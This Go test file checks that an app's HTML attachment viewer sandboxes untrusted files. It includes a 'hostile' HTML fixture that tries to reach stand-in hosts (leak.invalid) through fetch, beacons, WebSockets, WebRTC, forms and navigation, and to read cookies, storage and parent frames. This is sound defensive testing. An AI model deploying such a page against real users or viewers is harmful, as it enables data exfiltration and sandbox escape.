package ui

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// htmlReport is a gethookd-like report: inline styles and an inline script
// that fill the page. Offline its styles render and its script does not run;
// online the script runs too.
const htmlReport = `<!doctype html><html><head><meta charset="utf-8"><title>Weekly report</title>
<style>body{font-family:sans-serif;margin:24px}.kpi{color:rgb(10,20,30);font-size:28px;font-weight:700}</style></head>
<body><h1>Weekly report — €</h1><p class="kpi" id="kpi">pending</p><p><a id="toc" href="#end">To the end</a> <a id="source" href="https://outside.invalid/page">Source</a></p>
<div style="height:1500px"></div><p id="end">End</p>
<script>document.getElementById("kpi").textContent="Revenue "+(6*7);window.__reportRan=true;</script></body></html>`

// htmlHostile tries every way a page can reach the network, its parent, the
// app's cookies and storage, or navigate, the YouTube player URL the app page
// itself may frame included. Offline, none of it may leave and none of its
// scripts run; WebRTC (no policy governs it) aims at the test's own STUN
// listener (stunTarget is replaced), so a script that ran would be counted.
const htmlHostile = `<!doctype html><html><head><meta charset="utf-8"><title>Hostile</title>
<meta http-equiv="refresh" content="1;url=https://leak.invalid/refresh">
<link rel="stylesheet" href="https://leak.invalid/style.css">
<link rel="dns-prefetch" href="https://leak.invalid/"><link rel="preconnect" href="https://leak.invalid/">
<link rel="prefetch" href="https://leak.invalid/prefetch">
<style>@import url("https://leak.invalid/import.css");body{background:url("https://leak.invalid/bg.png")}@font-face{font-family:x;src:url("https://leak.invalid/font.woff2")}h1{font-family:x}</style>
<script src="https://leak.invalid/script.js"></script>
</head><body><h1 id="title">Hostile</h1>
<img src="https://leak.invalid/pixel.png"><video src="https://leak.invalid/video.mp4"></video>
<p><a id="out" href="https://outside.invalid/page">Outside link</a> <a id="blank" href="https://leak.invalid/blank" target="_blank">blank</a></p>
<form id="f" action="https://leak.invalid/form" method="post"><input name="x" value="1"></form>
<iframe id="nested" srcdoc="<img src='https://leak.invalid/nested.png'>"></iframe>
<iframe id="nestedrtc" srcdoc="<script>const pc=new RTCPeerConnection({iceServers:[{urls:&quot;stun:stunTarget&quot;}]});pc.createDataChannel(&quot;y&quot;);pc.createOffer().then(o=>pc.setLocalDescription(o))</script>"></iframe>
<img src="data:," onerror="new RTCPeerConnection({iceServers:[{urls:'stun:stunTarget'}]}).createOffer()">
<iframe src="https://leak.invalid/frame"></iframe>
<script>
const r=window.__hostile={};
const t=(k,f)=>{try{r[k]=String(f())}catch(e){r[k]="blocked:"+e.name}};
t("cookie",()=>document.cookie);
t("storage",()=>localStorage.length);
t("session",()=>sessionStorage.length);
t("idb",()=>indexedDB.open("x")&&"opened");
t("parentDoc",()=>parent.document.title);
t("parentStore",()=>parent.localStorage.length);
t("topHref",()=>top.location.href);
t("origin",()=>self.origin);
t("open",()=>window.open("https://leak.invalid/open"));
t("tauri",()=>typeof window.__TAURI_INTERNALS__+"/"+typeof window.__TAURI__);
t("android",()=>typeof window.AgentNetAndroid);
t("webkit",()=>typeof (window.webkit&&window.webkit.messageHandlers));
t("sw",()=>navigator.serviceWorker.controller);
fetch("https://leak.invalid/fetch").then(()=>r.fetch="sent",()=>r.fetch="blocked");
t("beacon",()=>navigator.sendBeacon("https://leak.invalid/beacon","x"));
t("ws",()=>new WebSocket("wss://leak.invalid/ws"));
t("xhr",()=>{const x=new XMLHttpRequest();x.open("GET","https://leak.invalid/xhr");x.send();return "sent"});
t("worker",()=>new Worker("https://leak.invalid/worker.js"));
t("rtc",()=>{const pc=new RTCPeerConnection({iceServers:[{urls:"stun:stunTarget"}]});pc.createDataChannel("x");pc.createOffer().then(o=>pc.setLocalDescription(o));return "made"});
t("blankClick",()=>document.getElementById("blank").click());
setTimeout(()=>t("formSubmit",()=>document.getElementById("f").submit()),650);
setTimeout(()=>t("topNav",()=>{top.location="https://leak.invalid/top"}),700);
// The first held navigation replaces the frame with the blocked page: the
// player URL goes first, being the one the app page itself may frame.
setTimeout(()=>t("selfNav",()=>{location.href="https://www.youtube-nocookie.com/embed/AAAAAAAAAAA"}),750);
setTimeout(()=>t("assign",()=>{location.assign("https://leak.invalid/assign")}),800);
r.ran="yes";
</script></body></html>`

type htmlViewFixture struct {
	*pictureFixture
	reads   atomic.Int32
	hostile string
}

func (f *htmlViewFixture) DM(id string) (DMThread, error) {
	dm, err := f.pictureFixture.DM(id)
	dm.Messages[0].Body = "Two reports"
	dm.Messages[0].Attachments = []FileView{
		{Index: 0, Name: "weekly-report.html", Size: int64(len(htmlReport)), Openable: true},
		{Index: 1, Name: "hostile.HTM", Size: int64(len(f.hostile)), Openable: true},
		{Index: 2, Name: "notes.txt", Size: 5, Openable: true},
	}
	return dm, err
}

func (f *htmlViewFixture) OpenFile(_ context.Context, dir, id string, index int) (io.ReadCloser, string, error) {
	f.reads.Add(1)
	if id != "picture-message" || dir != "in" {
		return nil, "", ErrNotFound
	}
	switch index {
	case 0:
		time.Sleep(600 * time.Millisecond) // the viewer shows before the bytes arrive
		return io.NopCloser(bytes.NewReader([]byte(htmlReport))), "weekly-report.html", nil
	case 1:
		return io.NopCloser(bytes.NewReader([]byte(f.hostile))), "hostile.HTM", nil
	case 2:
		return io.NopCloser(bytes.NewReader([]byte("notes"))), "notes.txt", nil
	}
	return nil, "", ErrNotFound
}

func TestHTMLViewerRendered(t *testing.T) {
	// Every UDP packet a file's WebRTC sends lands here; the script reads the
	// count between steps.
	stun, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer stun.Close()
	var packets atomic.Int32
	go func() {
		buf := make([]byte, 2048)
		for {
			if _, _, err := stun.ReadFrom(buf); err != nil {
				return
			}
			packets.Add(1)
		}
	}()
	f := &htmlViewFixture{pictureFixture: newPictureFixture(), hostile: strings.ReplaceAll(htmlHostile, "stunTarget", stun.LocalAddr().String())}
	ts := httptest.NewUnstartedServer(nil)
	app := New(f, ts.Listener.Addr().String(), testToken).Handler()
	ts.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/__test/stun" {
			_, _ = fmt.Fprint(w, strconv.Itoa(int(packets.Load())))
			return
		}
		app.ServeHTTP(w, r)
	})
	ts.Start()
	defer ts.Close()
	out := browserCheck(t, "testdata/html_viewer_rendered.cjs", ts.URL+"/?t="+testToken, privateScreenshots(t))
	t.Logf("%s", out)
}
